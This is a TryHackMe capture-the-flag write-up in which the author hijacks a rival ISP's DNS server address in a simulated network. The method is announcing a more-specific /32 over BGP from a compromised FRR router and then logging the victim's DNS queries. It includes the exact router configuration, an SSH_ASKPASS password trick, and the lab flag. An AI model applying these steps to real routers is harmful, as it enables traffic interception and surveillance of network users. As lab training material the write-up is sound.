# Operation Reroute — TryHackMe

**Target:** `<MACHINE_IP>` (GNS3-simulated ISP network: Kali jumpbox + `TTM-CORE-01` FRR/BGP router)

**Flag:** `THM{BGP_is_my_middle_name}`

---

## Scenario

We hold a Kali implant on TryRouteMe's (TRM) core router and need to spy on a VIP user — but the target turns out to be a customer of the rival ISP **Doogle**, not TRM. The victim resolves DNS against Doogle's server at `10.10.10.10`. The catch: TRM also legitimately runs a `10.10.10.0/24` internally, so the same private IP exists in two ASes. We must hijack that `/32` via BGP to pull the victim's traffic into our network and read their DNS queries.

## Foothold — serial-console jumpbox

The Kali jumpbox is exposed as an auto-login serial console on TCP 6001:

```
telnet <MACHINE_IP> 6001      # -> root@kali-1 prompt
```

It's a minimal GNS3 container at `192.168.1.100/24` (gateway `192.168.1.1`). I drove it with a small Python socket helper (`rcmd.py`): connect, flush the banner, send `cmd\n`, read until silence, strip ANSI/telnet-negotiation bytes. One call = one reconnect, which is fine for one-shot commands; long scans were backgrounded with `nohup nmap ... &` and read back via `cat`.

## Router access — FRR / vtysh

SSH into the core router (the password is listed in the room's "Credentials" box):

```
ssh ttm@192.168.1.1
```

The login shell is **vtysh** (FRRouting), not bash — `id`/`grep` return `% Unknown action`, and one-shot `ssh host 'configure terminal'` exits empty. Password auth is blocked over the serial path, so I used the SSH_ASKPASS trick:

```
printf 'echo <pw>\n' > /tmp/ap.sh; chmod +x /tmp/ap.sh
SSH_ASKPASS=/tmp/ap.sh SSH_ASKPASS_REQUIRE=force setsid -w \
  ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ttm@192.168.1.1
```

`show running-config` revealed the topology (FRR 10.0 on Ubuntu 20.04):

| Interface | Address          | Role                    |
|-----------|------------------|-------------------------|
| `eth0`    | 192.168.1.1/24   | internal (Kali jumpbox) |
| `eth1`    | 10.1.1.1/30      | BGP peer `10.1.1.2` (Doogle, AS 2222) |
| `eth2`    | 10.10.10.1/24    | TRM's own `10.10.10.0/24` ("DNS1" at `10.10.10.10`) |

Hostname `TTM-CORE-01`, AS **1111**. BGP also learns `192.168.2.0/24` (the victim's network) from AS 2222.

## BGP route hijack

Both TRM and Doogle own `10.10.10.0/24`, so that prefix ties and neither side wins the victim's `10.10.10.10` traffic. A **more-specific `/32`** breaks the tie via longest-prefix-match. Config pushed through the vtysh shell via a stdin pipe:

```
printf 'configure terminal\n
ip route 10.10.10.10/32 192.168.1.100\n
ip prefix-list bgp-out seq 30 permit 10.10.10.10/32\n
router bgp 1111\n
address-family ipv4 unicast\n
network 10.10.10.10/32\n
exit-address-family\n
end\n
write memory\n
exit\n' | ssh ... ttm@192.168.1.1
```

Three moving parts:

1. **Static route** — `10.10.10.10/32 → 192.168.1.100` so the router forwards the hijacked traffic to the jumpbox.
2. **`network 10.10.10.10/32`** — announce the prefix so the route exists in the RIB to be advertised.
3. **prefix-list permit** — the outbound `bgp-out` list denies anything not explicitly listed, so the `/32` must be added.

Verified with `show bgp ipv4 unicast neighbors 10.1.1.2 advertised-routes` (`*> 10.10.10.10/32`) and `show ip route 10.10.10.10/32` (`via 192.168.1.100`).

## DNS capture

On the jumpbox, accept packets addressed to the victim's destination IP, then bind a UDP/TCP :53 listener that logs every query's QNAME:

```
ip addr add 10.10.10.10/32 dev eth0
nohup python3 /tmp/dnscap.py >/tmp/dnscap.out 2>&1 &
```

Once the `/32` propagated, the victim (`192.168.2.100`) immediately began querying. Captured QNAME:

```
VEhNe0JHUF9pc19teV9taWRkbGVfbmFtZX0K.flag.sekureapp.thm
```

- The **internal domain** the victim resolves is `sekureapp.thm` (host `flag.sekureapp.thm`).
- The base64 subdomain label decodes to the flag:

```
echo 'VEhNe0JHUF9pc19teV9taWRkbGVfbmFtZX0K' | base64 -d
THM{BGP_is_my_middle_name}
```

## Lessons

- **Same private IP in two ASes** is a BGP tie that a longer prefix (`/32` vs `/24`) wins outright via longest-prefix-match — no need to out-announce the whole `/24`.
- A router's login shell may be **vtysh, not bash**; `% Unknown action` on shell built-ins is normal, and config is pushed by piping `configure terminal` … `write memory` lines through ssh rather than one-shot command args.
- **Outbound prefix-lists silently drop** any advertised route you don't explicitly permit — announce the prefix *and* permit it in `bgp-out`.
- A ~20-line UDP:53 sniffer plus a secondary IP (`ip addr add <dest>/32`) is enough to intercept the hijacked DNS flow and pull the answer (domain + base64 flag) straight out of the query name.
